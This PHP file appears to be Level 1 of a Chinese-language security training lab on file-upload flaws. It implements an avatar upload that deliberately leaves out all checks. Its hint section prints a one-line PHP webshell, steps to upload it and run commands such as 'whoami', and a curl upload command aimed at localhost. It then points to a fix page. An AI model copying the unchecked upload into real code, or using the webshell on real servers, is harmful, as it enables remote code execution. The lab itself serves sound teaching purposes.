<?php
/**
 * 文件上传 · Level 1：没有任何校验
 * 场景：头像上传功能，前端不限制、后端也不检查
 */

declare(strict_types=1);

require __DIR__ . '/../config.php';

$result = null;
$saved  = '';

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST' && isset($_FILES['file'])) {
    // ================== 漏洞点 ==================
    // 文件名原样使用、后缀不检查、类型不检查、内容不检查，
    // 用户传什么就存什么 —— 传一个 .php 就是一个 webshell。
    // （这里只用 basename() 防止跨目录写入，真实代码常常连这一步都没有）
    // ============================================
    $name = upload_basename($_FILES['file']);

    lab_log('UPLOAD-L1', $name, 'size=' . (int) ($_FILES['file']['size'] ?? 0));
    $result = store_upload($_FILES['file'], $name);
    $saved  = $name;
}

lab_header('文件上传 · Level 1：无任何校验', '场景：头像上传，前端不限类型、后端直接落盘');
?>

<section class="card">
  <h2>漏洞代码</h2>
<pre class="code">$name = basename($_FILES['file']['name']);   // 后缀不检查
move_uploaded_file($_FILES['file']['tmp_name'], UPLOAD_DIR . '/' . $name);</pre>
  <p class="meta">没有后缀白名单、没有 MIME 校验、没有内容校验、没有重命名 —— 四道防线一道都没有。</p>
</section>

<section class="card">
  <h2>上传入口</h2>
  <form method="post" enctype="multipart/form-data" class="form">
    <label for="file">选择要上传的文件</label>
    <div class="row">
      <input id="file" type="file" name="file" style="flex:1;padding:8px 0;border:0;background:transparent">
      <button type="submit">上传</button>
    </div>
  </form>
  <p class="meta">浏览器会限制你在文件选择框里挑 .php，那就先把脚本改名成 .jpg 再选，或者直接用下面的 curl。</p>
</section>

<?php if ($result !== null): ?>
<?php upload_card($result, $saved); ?>
<?php endif; ?>

<?php
$php = "<?php system(\$_GET['c']); ?>";
lab_hint(
    '<p>目标：传一个能被 PHP 解析的脚本上去，然后访问它执行命令。</p>'
    . '<ol class="steps">'
    . '<li>本地新建 <code>shell.php</code>，内容只有一行：<code>' . h($php) . '</code></li>'
    . '<li>上传它。因为没有任何校验，文件会原样落到 <code>uploads/shell.php</code>。</li>'
    . '<li>访问 <code>/uploads/shell.php?c=whoami</code>（Windows）或 <code>?c=id</code>，页面直接回显命令结果。</li>'
    . '</ol>'
    . '<p>不想用浏览器选文件，用命令行更直观（把文件名伪装成 jpg 也能传，因为本关根本不看后缀）：</p>'
    . '<pre class="code">curl -F "file=@shell.php;filename=shell.php" http://127.0.0.1:8099/upload/up-level1.php</pre>'
);
?>

<section class="card">
  <h2>思考</h2>
  <p class="sub" style="margin-bottom:0">
    「上传目录」和「可执行目录」是同一个目录，是这条链路成立的前提。
    只要上传的文件能落在 Web 能解析的路径下，<strong>任何后缀/类型校验只要被绕过一次，就等于 RCE</strong>。
    修复思路见 <a href="/fix/upload.php">修复对照 · 文件上传</a>。
  </p>
</section>

<?php lab_footer(); ?>
